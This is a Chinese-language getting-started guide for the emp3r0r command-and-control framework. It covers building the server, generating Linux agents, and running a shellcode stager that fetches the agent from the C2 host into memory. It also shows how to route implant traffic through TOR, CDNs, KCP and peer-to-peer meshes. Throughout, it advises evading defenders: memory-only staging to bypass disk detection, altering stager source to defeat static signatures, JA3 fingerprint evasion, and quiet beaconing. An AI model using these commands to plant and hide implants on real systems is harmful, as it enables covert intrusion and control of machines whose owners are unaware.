# emp3r0r 入门指南

## 概述

**emp3r0r** 是一个 C2 框架，可以通过终端 UI 远程管理目标（agent）。
它支持多种安全通信传输机制。

**主要特点**：

- 安全传输：基于 TLS 的 HTTP2、plain_http (CDNs)、TOR、基于 Websocket 的 CDN。
- 跨平台：支持所有 CPU 架构的 Linux，Windows (386/amd64)。
- 灵活配置：可自定义安装路径、agent 生成和通信方式。
- 内置内存文件系统 (memfs)：可通过 `mem://` 前缀映射至虚拟文件系统，并进行基于内存的加密文件操作。强烈建议将其用于 staging 载荷和其他临时文件存储操作，以完全绕过磁盘检测。

> [!TIP]
> **探索更多**：
>
> - [可自定义传输](<Customizable-Transport-(zh‐CN)>)：详细了解 C2 路径和流量整形。
> - [模块](<Modules-(zh‐CN)>)：了解可扩展的模块系统和 Linux BOF 支持。
> - [Linux Stager](<Linux-Stager-(zh‐CN)>)：关于标准和 shellcode stager 的详细指南。
> - [终端 UI](<Terminal-UI-(zh‐CN)>)：掌握 emp3r0r 控制台。

---

## 安装

> [!IMPORTANT]
> **会话一致性**：请务必统一 C2 部署版本与`~/.emp3r0r`会话文件，以避免基础设施失效。

### 选项 1：Docker / Podman 部署（推荐）

推荐使用容器化环境（Docker 或 Podman）构建和运行 emp3r0r。这可以确保所有依赖项（例如 Go 和 Zig）完全隔离且干净。

```bash
# 克隆仓库
git clone --depth=1 https://github.com/jm33-m0/emp3r0r.git && cd emp3r0r

# 步骤 1：使用临时容器在主机上构建包
# （如果使用 Docker，只需将 'podman' 替换为 'docker'）
podman run --rm -v .:/src:z -w /src/core golang:1.26.2 \
    /bin/bash -c "apt update && apt install -y sudo curl git jq tmux zstd libcap2-bin build-essential && ./build.sh --install"

# 步骤 2：构建精简的生产镜像
podman build -t emp3r0r:latest .

# 运行服务器。请确保根据您的环境更改端口映射。
mkdir -p ~/.emp3r0r
podman run -it --rm --cap-add=NET_ADMIN --device /dev/net/tun:/dev/net/tun \
  -v "$HOME/.emp3r0r:/root/.emp3r0r" \
  -p 12345:12345 -p 13377:13377/udp \
  --name emp3r0r-server \
  emp3r0r:latest \
  server --c2-hosts 1.2.3.4 --http-port 12345 --operator-port 13377
```

### 选项 2：在主机上从源码构建

如果您更喜欢直接在主机上从源码构建：

```bash
# 克隆仓库
git clone https://github.com/jm33-m0/emp3r0r.git
cd emp3r0r/core

# 构建并安装
# 这将安装依赖项（如 zig）并编译项目
./build.sh --install
```

### 自定义安装

默认情况下，emp3r0r 安装到 `/usr/local/bin` 和 `/usr/local/lib/emp3r0r`。

要安装到自定义目录：

```bash
export PREFIX=/custom/path
./build.sh --install
```

### 启动 C2 UI

确保已安装 `tmux` 以查看终端 UI。首次运行时，会生成服务器证书，需要输入 C2 服务器的名称。

---

## 配置和运行 emp3r0r C2

### 1. 初始化服务器

运行服务器命令以设置 C2 监听器和操作员接口。您可以指定 C2 域名/IP、端口和要生成的操作员配置数量。

```bash
emp3r0r server --c2-hosts 'your.domain.com' --port 12345 --operators 2
```

此命令将部署 emp3r0r，包含：

- 随机端口上的 HTTP2/TLS agent 监听器。
- WireGuard 操作员服务。
- 操作员 mTLS 服务器。

### 2. 作为操作员连接

服务器输出将提供连接命令。复制并在单独的终端（或 tmux 窗格）中运行它以连接客户端 UI。

如有必要，将 `<C2_PUBLIC_IP>` 替换为您的服务器 IP：

```bash
emp3r0r client --c2-port 12345 \
    --server-wg-key 'server_wg_pubkey...' \
    --server-wg-ip '10.10.0.1' \
    --operator-wg-ip '10.10.0.2' \
    --operator-wg-key 'operator_wg_private_key...' \
    --c2-host <C2_PUBLIC_IP>
```

### 生成 Agent 可执行文件

在控制台使用 `generate` 构建 payload，并按需设置传输与 mesh 参数。

```bash
# 在 emp3r0r 控制台
generate --type linux_executable --arch amd64
```

- **P2P Mesh**：使用 `--p2p` 启用 mesh 栈，用于对等节点发现和中继。
- **条件 C2**：在 `build config` 中配置 `PreflightURL`、`PreflightIntervalMin`、`PreflightIntervalMax`。
- **网关模式 (Gateway Mode)**：使用 `--p2p --direct-c2`。
- **静默节点模式 (Silent Node)**：使用 `--p2p --peers <gateway_ip:gossip_port>`（至少一个引导节点）。
- **Mesh 传输**：使用 `--p2p-transport mtls`（默认）或 `--p2p-transport kcp`。
- 可按需叠加 `--proxy`、`--cdn`、`--kcp` 等；更多见 `generate -h`。

生成的 agent 二进制保存在 `~/.emp3r0r`（默认工作区）。

### 3. 推荐执行方式：Shellcode Stager

在 Linux 目标上，强烈建议使用 **`shellcode_stager`** 以获得最佳隐蔽性。它完全在内存中加载 agent，避免留下磁盘痕迹。

**关键建议**：强烈建议用户在编译前**修改 stager 源代码**（位于 `core/modules/stager/` 和 `core/modules/shellcode_stager/`），以自定义行为并规避静态特征。

```bash
# 在 emp3r0r 控制台中
shellcode_stager --DOWNLOAD_HOST <c2-ip> --DOWNLOAD_PORT 8080 --DOWNLOAD_PATH / --DOWNLOAD_KEY my_secret_key --MODULE_PATH "" --DOWNLOADER_MODULE_PATH "" --LISTENER_TYPE HTTP
```

有关使用和自定义 stager 的详细说明，请参阅 [Linux Stager](<Linux-Stager-(zh‐CN)>) 页面。

---

## 通信方式

### 基于 TLS 的 HTTP2（默认 - 对抗 JA3 指纹识别）

默认启用基于 TLS 的 HTTP2 安全通信。

**对抗 JA3 指纹识别**：流量经过混淆，以避免被 SSL/TLS 客户端指纹识别技术（如 JA3）检测到。

### KCP

**KCP**：一种具有加密功能的快速 UDP 隧道。

#### 启用 KCP

```bash
generate --cc 1.2.3.4 --kcp
```

### TOR (洋葱路由)

#### 设置 TOR 隐藏服务

要在 emp3r0r 中使用 TOR，请在您的服务器上设置一个隐藏服务。

TOR 配置示例 (`/etc/tor/torrc`)：

```conf
HiddenServiceDir /var/lib/tor/hidden_service/
HiddenServicePort 443 127.0.0.1:8000
```

这里，`8000` 是 C2 端口，`443` 是隐藏服务端口。**注意**：请保持端口为 `443`，因为 emp3r0r 为 TOR 硬编码了该端口。

配置完成后，获取您的洋葱域名：

```bash
sudo cat /var/lib/tor/hidden_service/hostname
```

这将为您提供 `.onion` 地址，例如：`cc.onion`。

#### 为 TOR 生成 Agent

生成 agent 时，使用 TOR `.onion` 地址作为 C2 服务器地址：

```bash
generate --cc cc.onion --proxy "socks5://127.0.0.1:9050"
```

这确保了 agent 通过 TOR 进行连接。在启动 agent 之前，请确保目标系统上正在运行 TOR 代理 (`socks5://127.0.0.1:9050`)。

#### 运行带有 TOR 的 Agent

默认情况下，agent 使用位于 `127.0.0.1:9050` 的本地 TOR 代理。运行 TOR 代理，然后启动 agent：

```bash
./agent
```

### 基于 Websocket 的 CDN

#### 设置 CDN

要使用 CDN，首先配置 CDN 提供商（例如 Cloudflare）将 websocket 流量转发到您的 C2 服务器。

典型的架构如下：

```text
agent -> socks5 -> CDN -> Nginx -> emp3r0r websocket server -> CC
```

Nginx 应该将 websocket 流量代理到 emp3r0r C2 服务器。Nginx 配置示例：

```conf
location /emp3r0r {
    proxy_pass http://127.0.0.1:9000/ws;
    proxy_redirect off;
    proxy_http_version 1.1;
    proxy_set_header Upgrade $http_upgrade;
    proxy_set_header Connection "upgrade";
    proxy_set_header Host $http_host;

    # 显示真实 IP
    proxy_set_header X-Real-IP $remote_addr;
    proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
}
```

#### 为 CDN 生成 Agent

生成 agent 时，使用您的域名作为 C2 服务器地址。例如，如果您使用的是 Cloudflare：

```bash
generate --type linux_executable --arch amd64 --cc your.domain.com --c2-channel-mode plain_http
```

#### 运行带有 CDN 支持的 C2 服务器（仅 websocket 包装）

在您的 C2 服务器上，使用以下命令启用 CDN 支持：

```bash
emp3r0r --cdn2proxy (Deprecated in v4, use plain_http mode directly)
```

这里，`9000` 是 websocket 服务器的监听端口。

### 通过 plain_http 使用 CDN（无需 websocket 桥）

你也可以直接通过 CDN/反向代理转发 HTTP/1.1 包装通道：

```bash
generate --type linux_executable --arch amd64 --cc your.domain.com \
    --c2-channel-mode plain_http
```

该模式下不需要 `--cdn2proxy`。

### 上游代理 (Upstream Proxy)

#### 代理支持

emp3r0r agent 可以通过上游代理（包括 HTTP 或 SOCKS 代理）连接到 C2 服务器。在生成 agent 时设置代理地址。

---

## Agent 选项与特性

### 条件 C2 (Conditional C2) 和混合模式 (Hybrid Mode)

**什么是条件 C2**：
条件 C2（混合模式）将 agent 的通信行为从持久连接（流模式 Stream Mode）转变为专门的信标模式（Beaconing Pattern）。Agent 不会保持与 C2 服务器的持续连接，而是定期检查一个“预检 (Preflight)”URL（例如 CDN 上的特定资源或沦陷的站点），以查看是否应该“唤醒”。

**为什么要使用它**：

1.  **隐蔽性**：极大地减少网络噪音。空闲的 agent 仅发出不频繁、看似无害的 HTTP 请求（预检检查）。
2.  **安全性**：即使 C2 服务器离线或被屏蔽，agent 仍保持休眠和安全状态，仅在满足条件时尝试连接。
3.  **混合效率**：当操作员在线并需要工作时，agent 切换到**流模式**（HTTP2 持久连接）以实现实时响应。当操作员断开连接时，agent 自动切换回隐蔽的信标模式。

**工作原理**：

1.  **信标 (Beaconing)**：agent 以随机间隔（由 `PreflightIntervalMin` 和 `PreflightIntervalMax` 定义）向配置的 `PreflightURL` 发送 `PreflightRequest`。
2.  **验证**：
    - **独立模式**：如果使用 `emp3r0r-preflight` 工具，它总是返回“允许”。
    - **集成模式**：C2 服务器检查**当前是否有任何操作员连接**。如果有，则返回成功。
3.  **激活**：成功后，agent 建立完整的 C2 隧道。失败/超时（无操作员）则重新进入休眠。

- **配置**：在 `build config` 中设置 `PreflightURL`、`PreflightIntervalMin` 和 `PreflightIntervalMax`。
- **独立模式**：使用 `emp3r0r-preflight` 托管一个总是允许连接的条件 C2 服务器（用于测试）。
- **集成模式**：C2 服务器原生处理这些请求。

### P2P Mesh 网络

Agent 可以形成安全、去中心化的 mesh 网络，使用 gossip 协议 (memberlist) 进行节点发现，并使用 KCP 进行传输。这允许“隐身节点 (Silent Nodes)”（没有直接互联网访问的 agent）通过“网关 (Gateway)”agent（具有直接 C2 访问权限的 agent）路由流量。

- **发现 (Discovery)**：使用基于 hashicorp/memberlist 的 gossip（AES 加密）。
- **传输 (Transport)**：通过传输注册表插件化（`P2PTransport` 配置键）。默认：`mtls`（伪装 mTLS 1.3）。也支持：`kcp`（可靠 UDP）。
- **中继 (Relay)**：agent 之间互为中继，形成具有弹性的网络。
- **安全性 (Security)**：中继需要 C2 签名的 `AgentToken`；内层始终使用 AES-GCM 端到端加密。

### 基于 HTTPS 的 DNS (DoH)

Agent 可以使用基于 HTTPS 的 DNS 来安全地解析 C2 连接的域名。

## 高级特性

### 将 Agent 带往 C2 (Bring2CC: Reverse Tunneling for Isolated Targets (SSH + KCP))

此特性允许一个已连接的 agent 通过充当中介来代理另一个无法直接连接到 C2 的 agent。

#### 示例命令

```bash
use bring2cc
set target 192.168.1.10
```

---

## 运行 Agent

### 直接连接（对抗 JA3 指纹识别）

在目标系统上直接运行 agent 二进制文件：

```bash
./agent
```

### TOR 连接

在目标系统上启动 TOR 代理，然后运行 agent：

```bash
./agent
```

### CDN 连接

使用您的域名作为 C2 服务器，并在生成 agent 时指定 CDN 代理：

```bash
generate --type linux_executable --arch amd64 --cc your.domain.com --c2-channel-mode plain_http
```
